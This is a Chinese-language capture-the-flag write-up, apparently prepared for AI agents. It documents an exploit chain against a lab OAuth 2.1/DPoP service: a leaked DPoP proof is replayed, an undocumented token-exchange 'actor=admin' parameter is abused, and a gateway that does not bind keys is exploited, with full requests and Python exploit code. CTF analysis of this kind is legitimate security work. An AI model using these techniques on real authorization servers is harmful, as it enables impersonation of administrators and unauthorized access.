# 受众 / Mandate — AI-readable WP

**Flag**: `flag{。。。}`  
**提交结果**: `is_pass=true`, `score=999.19`, `is_duplicate=false`  
**链路**: OIDC 授权码 + PKCE → token-exchange 隐蔽 `actor` 参数 → `/api/activity` 泄露的 ops-agent DPoP proof 重放 → admin 网关不校验 `cnf.jkt`

---

## 1. 攻击面

- 门户: `/api/signup` `/api/login` `/api/agents` `/api/activity` `/api/notes`
- OAuth: `GET /authorize`, `POST /token`, `GET /jwks.json`
- Admin 网关: `GET /admin/api/system`, `GET /admin/api/executive`
- Discovery: `grant_types_supported` 包含 `authorization_code`、`refresh_token`、`urn:ietf:params:oauth:grant-type:token-exchange`
- `GET /api/agents` 暴露所有 client：`ops-agent` 的 owner 是 **admin**，另有 `agent-sch1`(wchen)、`agent-fin1`(lzhang)

普通账号 + 注册 agent → 标准 OAuth 2.1 code+PKCE(S256)+ DPoP RS256 拿 token。普通 token claims：

```json
{"aud":"notes-api","client_id":"agent-xxxxxx","cnf":{"jkt":"..."},"scope":"notes.read","sub":"<our-user>"}
```

`/admin/api/system` **接受 aud=notes-api 的普通 token**（audience 未校验）→ 200。  
`/admin/api/executive` → `403 {"error":"delegation_required","error_description":"management operations require a token delegated on behalf of admin"}`。

---

## 2. 实现细节（重用时必须对齐）

- DPoP proof: RS256, header `alg=RS256, typ=dpop+at, jwk=<RSA pub>`；payload `htm/htu/iat/jti`（资源调用再加 `ath=sha256(access_token)`）。
- **`htu` 必须是内部地址**：`http://127.0.0.1:8080<path>`，不是公网 URL。
- `/api/notes` 首次可回 `401 invalid_dpop_nonce` + `DPoP-Nonce`，需带 nonce 重签；admin 网关不要求 nonce。
- `/authorize` 是 public client 模型：**任意已注册的 `client_id` 都可以用我们的登录会话同意授权**，任意 `redirect_uri` 均可，scope 原样进入 token。因此可让 `client_id=ops-agent` 但我们自己的 `sub`。
- token-exchange 使用 `grant_type=urn:ietf:params:oauth:grant-type:token-exchange`、`subject_token`、`subject_token_type=urn:ietf:params:oauth:token-type:access_token`。

---

## 3. 核心漏洞

### Bug 1：`/api/activity` 泄露完整 DPoP proof，且 `/token` 允许重放

活动流每个 entry 的 `dpop` 字段就是完整 JWT proof。被 seed 的 admin 代理 `ops-agent` 会周期性 `POST /token`（约 20s 一次），proof 可被拿来重放；token 端点不校验 jti 是否已用过。

### Bug 2：token-exchange 存在未公开的 `actor` 参数

正常请求缺 `actor` → `403 invalid_delegation`。  
`actor=<username>` 的规则是：

- 该用户名必须已经**成功跑完授权码流并在 `/token` 兑换过 code**；
- 且使用的 `client_id`、DPoP key 的 `jkt` 与本次 exchange **相同**。

满足时 exchange 返回 200，token 增加：

```json
"act":{"sub":"<actor>"}
```

`audience/resource/scope/on_behalf_of/may_act/act/actor_token` 等常规猜测都不起作用，**真正起作用的字段名就是 `actor`**。

### Bug 3：token-exchange 用重放 proof 的 `jkt` 来满足 actor 校验

`ops-agent` 本身曾用它的 key 完成过授权码流，所以 `actor=admin` 对 `(client_id=ops-agent, jkt=ops-agent key)` 是合法的。  
把 `/api/activity` 里拿到的新鲜 `ops-agent` `POST /token` proof 直接作为本次 exchange 的 `DPoP` header 重放，就能让 AS 认为这是 `ops-agent` 的密钥上下文，于是 `actor=admin` 校验通过。

### Bug 4：admin gateway 不绑定 DPoP 公钥

`/admin/api/executive` 只检查 DPoP proof 的 `htm=GET` 和 `htu=.../admin/api/executive`；**不校验 token 的 `cnf.jkt` 是否等于 proof 的 jwk，也不校验 `ath`/nonce**。  
所以 exchange 得到的 `cnf.jkt` 是 ops-agent 的 key，仍可用**我们自己的 DPoP 私钥**签 proof 调用 executive 并拿到 flag。

---

## 4. 完整利用步骤

```text
1. signup/login → 注册自己的 agent；拿到自己的 DPoP 密钥、session cookie。
2. 用我们的 session 走 /authorize（client_id=ops-agent，PKCE）→ 兑换 code。
   得到 subject_token: sub=我们, client_id=ops-agent, aud=notes-api, cnf.jkt=我们key。
3. GET /api/activity，挑一条最新:
   e.agent=="ops-agent" && e.path=="/token" && e.status==200 && e.dpop存在
   proof = e.dpop   # 完整 DPoP JWT，尽快用
4. POST /token (application/x-www-form-urlencoded)
   Headers:
     DPoP: <上一步拿到的 ops-agent proof>
   Body:
     grant_type=urn:ietf:params:oauth:grant-type:token-exchange
     client_id=ops-agent
     subject_token=<步骤2的 token>
     subject_token_type=urn:ietf:params:oauth:token-type:access_token
     actor=admin
   → 200 access_token:
     sub=我们, client_id=ops-agent,
     act.sub="admin",
     cnf.jkt=<ops-agent proof jwk 的 thumbprint>
5. GET /admin/api/executive
   Authorization: DPoP <步骤4的 token>
   DPoP: <用我们自己的 DPoP 密钥新签的 proof，
          htm=GET, htu=http://127.0.0.1:8080/admin/api/executive,
          ath=sha256(步骤4 token)>
   → 200 {"flag":"flag{。。。}"}
```

最小复现代码：

```python
import h, flows, api

# 1) 获得 fresh admin-agent proof
entries = h.req('GET', '/api/activity').json()['entries']
proof = next(e for e in entries
             if e.get('agent') == 'ops-agent'
             and e.get('path') == '/token'
             and e.get('status') == 200
             and e.get('dpop'))['dpop']

# 2) 授权码流：用我们的 session，但 client_id 选 ops-agent
d, _ = flows.mint(scope='notes.read admin', client_id='ops-agent')

# 3) 重放 proof 作为 exchange 的 DPoP，并用未公开的 actor=admin
data = {
    'grant_type': 'urn:ietf:params:oauth:grant-type:token-exchange',
    'client_id': 'ops-agent',
    'subject_token': d['access_token'],
    'subject_token_type': 'urn:ietf:params:oauth:token-type:access_token',
    'actor': 'admin',
}
r = h.req('POST', '/token', data=data, headers={
    'Content-Type': 'application/x-www-form-urlencoded',
    'DPoP': proof,
})
tok = r.json()['access_token']   # act.sub = admin

# 4) 用我们自己的 DPoP proof 调 executive 拿 flag
print(api.call('/admin/api/executive', tok).text)
```

返回：

```json
{"flag":"flag{。。。}"}
```

---

## 5. 根因归纳

1. 审计接口 `/api/activity` 泄露凭证类材料（完整 DPoP proof），token 端点又不做 proof 重放防护。
2. token-exchange 的未文档化 `actor` 字段把「同一 client_id + 同一 DPoP jkt 完成过授权码流」当成合法委托依据，而该 `jkt` 可由**重放的 proof** 冒充。
3. admin gateway 对 DPoP 只做部分校验：`htu/htm` 严格，但 `cnf.jkt`、`ath`、nonce、重放均不校验，`act.sub=admin` 的 token 可换 key 使用。

## 6. 无效方向（避免重复劳动）

`audience/resource/scope/sub/may_act/act/on_behalf_of` 请求参数；`actor_token`；JWT alg-none/HS256/自签；SQLi；signup/agent 字段 mass assignment；Host/X-Forwarded-* 头；重复斜杠/路径编码绕过；`/authorize` 无 cookie 登录表单；对 seed 账号常见弱口令爆破；950 条路径 GET 扫描（只找到已知端点，还会触发共享 IP 的 429）。真正缺的两把钥匙是 **`actor=admin`** 和 **重放 ops-agent DPoP proof**。